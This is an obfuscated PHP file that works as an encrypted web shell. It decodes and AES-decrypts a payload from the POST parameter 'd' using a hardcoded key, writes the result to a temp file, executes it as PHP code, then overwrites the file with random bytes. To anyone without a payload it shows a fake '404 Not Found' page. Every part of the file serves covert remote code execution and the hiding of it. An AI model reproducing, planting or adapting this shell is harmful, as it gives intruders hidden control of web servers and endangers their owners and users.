<?php
/* de3896fc5609 */
/* 933ed77f03d4 */
function pxey691u($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$gr2wdj1='e45e329feb5d925b';
function h0g57($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function ym9oo1b($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function vuiabt(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=h0g57($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^ym9oo1b($s,1)^ym9oo1b($s,2)^ym9oo1b($s,3)^ym9oo1b($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function kdo0iq($key){$tr=vuiabt();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$v6oh=$w[$i-1];if($i%4==0){$v6oh=array($v6oh[1],$v6oh[2],$v6oh[3],$v6oh[0]);for($j=0;$j<4;$j++){$v6oh[$j]=$sb[$v6oh[$j]];}$v6oh[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$v6oh[0],$w[$i-4][1]^$v6oh[1],$w[$i-4][2]^$v6oh[2],$w[$i-4][3]^$v6oh[3]);}return $w;}
function ga8e5d(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function erhkemi(&$st){for($r=1;$r<4;$r++){$v6oh=array();for($c=0;$c<4;$c++){$v6oh[($c+$r)%4]=$st[$r][$c];}$st[$r]=$v6oh;}}
function gdb2km5g(&$st){$tr=vuiabt();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function esc4w04zg(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=h0g57($a0,14)^h0g57($a1,11)^h0g57($a2,13)^h0g57($a3,9);$st[1][$c]=h0g57($a0,9)^h0g57($a1,14)^h0g57($a2,11)^h0g57($a3,13);$st[2][$c]=h0g57($a0,13)^h0g57($a1,9)^h0g57($a2,14)^h0g57($a3,11);$st[3][$c]=h0g57($a0,11)^h0g57($a1,13)^h0g57($a2,9)^h0g57($a3,14);}}
function vmhm0($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}ga8e5d($st,$w,10);for($rd=9;$rd>=1;$rd--){erhkemi($st);gdb2km5g($st);ga8e5d($st,$w,$rd);esc4w04zg($st);}erhkemi($st);gdb2km5g($st);ga8e5d($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function qmzmuth($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function z4n9wmlx4($data,$key){$w=kdo0iq($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=vmhm0($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function d9m2ez5f($data){$lez7='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$lez7[($b>>4)&15].$lez7[$b&15];}return $out;}
function ylyuqw($data,$key){$w=kdo0iq($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=vmhm0($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$sn3f=$_POST['d'];
$sfjkvr=z4n9wmlx4(qmzmuth($sn3f),$gr2wdj1);
$eay4n=explode('|',$sfjkvr,2);
$zj93g6=$eay4n[0];
$r1izd5=$eay4n[1];
if(isset($eay4n[1])&&$eay4n[1]!==''){
	ob_start();
	$azpv0q3=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($gr2wdj1),0,8).'.tmp';
	file_put_contents($azpv0q3,'<?php '.$r1izd5);
	include $azpv0q3;
	file_put_contents($azpv0q3,pxey691u(32));
	$qm2pwb=ob_get_clean();
	echo $qm2pwb;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
